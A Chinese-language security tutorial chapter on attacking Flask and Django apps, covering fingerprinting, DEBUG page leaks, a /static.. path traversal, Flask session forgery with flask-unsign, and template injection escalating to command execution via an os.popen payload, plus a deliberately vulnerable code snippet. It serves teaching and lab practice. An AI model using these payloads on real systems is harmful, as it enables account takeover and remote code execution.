框架
========================================

本节导学
----------------------------------------
学完这一节，你能从一个 Cookie 判断目标用的是 Flask 还是 Django，能说清 Django 的 ``DEBUG`` 与静态目录配置为什么会泄露源码，也能在本地复现一次 Flask 客户端 Session 伪造与模板注入。
前置知识：HTTP 头与 Cookie、模板引擎的基本概念、Python 序列化与格式化字符串（见 ``python/unserialize`` 与 ``python/fmtstr``）。
工作中它出现在：打点阶段的指纹识别、审"内部工具没关 DEBUG"这类常见问题、以及判断一个看似无害的会话 Cookie 能不能改成管理员。

原理
----------------------------------------
两个框架的设计取向不同，风险点也不同。Django 把安全相关能力做成"配置项"（``DEBUG``、``ALLOWED_HOSTS``、``SECRET_KEY``、静态目录），配错就泄露；Flask 把会话放在客户端（Cookie 里存签名后的数据），密钥一泄露就等于会话可伪造。类比两种保险柜：Django 是门锁很多的柜子，只要有一扇没关上就能看进去；Flask 是把东西放在你手里的信封里，只靠一枚火漆印防伪，印章被仿制就全盘皆输。

因果链（Flask）：会话数据在客户端 → 服务端只验签不加密 → 签名用 ``SECRET_KEY`` → 密钥若弱或泄露 → 攻击者可以自己造一份"我是管理员"的会话 → 服务端验签通过、直接信任。

因果链（Django）：``DEBUG=True`` 时异常页会渲染完整配置与调用栈 → 页面本身就是信息泄露；静态目录配置错时 ``/static..`` 能被规范化成上层目录 → 源码被读走。

分类与判断
----------------------------------------
按框架分，判据是响应特征。
- Django：错误页有明显的 ``DisallowedHost``、``Page not found (404)`` 风格，表单里有 ``csrfmiddlewaretoken``
- Flask：``Server: Werkzeug``、Cookie 以 ``.`` 分段且第二段是签名，``session`` 值看起来像 base64
- 其他：FastAPI、Tornado 的报错页风格不同，先定框架再谈漏洞

按漏洞类型分，判据是"改哪一处能改变结果"。
- 会话伪造：改 Cookie 后权限变化
- 模板注入：``{{7*7}}`` 被求值
- 源码/配置泄露：异常页、``/static..``、``.git``、``settings.py``
- 调试控制台：``/console`` 可访问，需要 PIN

前置知识速查
----------------------------------------
- Flask 会话格式：``base64(zlib(payload)).timestamp.signature``，三段用 ``.`` 分隔
- 签名算法：默认 HMAC-SHA1，密钥是 ``SECRET_KEY``
- Django 配置面：``DEBUG``、``SECRET_KEY``、``ALLOWED_HOSTS``、``STATIC_ROOT``、``DATABASES``
- Django 自检：``python manage.py check --deploy``
- 模板注入探针：``{{7*7}}``、``${7*7}``、``<%= 7*7 %>``

环境准备
----------------------------------------
- 一个本地 Django 项目，``DEBUG=True``，故意留一个会抛异常的视图，地址统一写 ``http://app.example.com:PORT``
- 一个本地 Flask 项目，``SECRET_KEY`` 设成弱口令，带一个登录后返回 admin 的视图
- ``flask-unsign`` 与一个常用密钥字典，用于离线爆破
- Burp 或 mitmproxy，用来改 Cookie 与参数

第一步：先定框架
----------------------------------------
::

    curl -sI http://TARGET:PORT/
    curl -s http://TARGET:PORT/not-exist | head -20
    curl -s -D - -o /dev/null http://TARGET:PORT/ | grep -i -E 'set-cookie|server'

应看到：Django 的 404 页会列出可用路由（``DEBUG`` 开启时）；Flask 常回 ``Server: Werkzeug``；``Set-Cookie`` 里出现 ``session=`` 且值带两个 ``.`` 说明是 Flask 客户端 Session。

第二步：看 Django 的异常页泄露了什么
----------------------------------------
::

    # 触发一个异常，观察页面内容
    curl -s "http://TARGET:PORT/boom/" | grep -E 'SECRET_KEY|DATABASES|ALLOWED_HOSTS|Environment'

应看到：页面里出现完整 settings、环境变量与调用栈。判据是"能不能读到 ``SECRET_KEY``"，读到就能进一步伪造会话或签名。

第三步：静态目录配置导致的源码泄露
----------------------------------------
::

    curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' 'http://TARGET:PORT/static..'
    curl -s 'http://TARGET:PORT/static../settings.py' | head

应看到：``/static..`` 返回 301 并重定向到 ``/static../``，随后能读到上层目录文件。根因是 Nginx 为 Django 做反向代理时 ``alias`` 与 ``location`` 写错，把目录边界放开了。

第四步：Flask 会话的读取与伪造
----------------------------------------
::

    # 1) 解码（不需要密钥）
    flask-unsign --decode --cookie "SESSION_VALUE"

    # 2) 用字典爆破密钥
    flask-unsign --unsign --cookie "SESSION_VALUE" --wordlist WORDLIST

    # 3) 用命中的密钥签一份新会话
    flask-unsign --sign --cookie "{'user':'admin','is_admin':True}" --secret SECRET_KEY

应看到：第一步输出明文 JSON，能看清字段名；第二步打印命中密钥；第三步输出新 Cookie。把新 Cookie 发回去后，页面从"未登录"变成管理员视图，这就是完整证据链。

第五步：模板注入
----------------------------------------
::

    # 服务端危险写法
    return render_template_string("hello " + request.args.get("name"))

    # 递进验证
    curl -s "http://TARGET:PORT/?name={{7*7}}"
    curl -s "http://TARGET:PORT/?name={{config}}"
    curl -s "http://TARGET:PORT/?name={{cycler.__init__.__globals__.os.popen('id').read()}}"

应看到：第一步返回 49，第二步打印出 Flask 配置（含 ``SECRET_KEY``），第三步返回命令结果。三步递进就是"求值 → 读配置 → 执行代码"的标准证据。

验证与判读
----------------------------------------
- 成功：会话伪造后权限变化、模板返回计算结果、页面泄露密钥，三者都是硬证据
- 只有 49：说明模板注入成立，但沙箱或过滤挡住了后续步骤
- 爆破不命中：密钥不在字典里，改走配置泄露或源码泄露拿密钥
- 失败时先查三件事：Cookie 是否被重新签名、目标是否换了模板引擎、代理是否改写了路径

常见坑
----------------------------------------
- 现象：``/static..`` 返回 404。原因：Nginx 配置正确，或用了 ``try_files``。
- 现象：``flask-unsign`` 解码失败。原因：Cookie 被 URL 编码，先解码再处理。
- 现象：伪造的会话被登出。原因：服务端还校验了过期时间或 session 版本号。
- 现象：``{{7*7}}`` 原样输出。原因：输入被转义，或没走模板渲染。
- 现象：Django 异常页只显示 500。原因：``DEBUG=False``，改从日志与静态文件切入。

练习
----------------------------------------
1. 用三条请求判断目标是 Django 还是 Flask，写出依据
2. 在本地 Flask 项目里爆破一次 ``SECRET_KEY``，并伪造管理员会话
3. 复现 ``/static..`` 源码泄露，说明 Nginx 该怎样配置才不泄露
4. 用 ``{{7*7}}`` 到命令执行的三步递进，记录每一步的响应差异
5. 组合题：目标 ``DEBUG=False`` 且密钥不在字典里，设计一条仍能拿到密钥的路径

小结
----------------------------------------
原理：Django 的风险在配置面，Flask 的风险在客户端会话与模板渲染。
判据：Cookie 结构定框架、配置泄露定深度、模板求值定执行。
动作：先指纹，再找配置或密钥泄露，最后用签名或模板完成验证。

参考链接
----------------------------------------
- `Django 安全主题文档 <https://docs.djangoproject.com/en/stable/topics/security/>`_
- `Django 部署检查清单 <https://docs.djangoproject.com/en/stable/howto/deployment/checklist/>`_
- `Flask 官方文档：Session <https://flask.palletsprojects.com/en/stable/quickstart/#sessions>`_
- `Werkzeug 官方文档 <https://werkzeug.palletsprojects.com/>`_
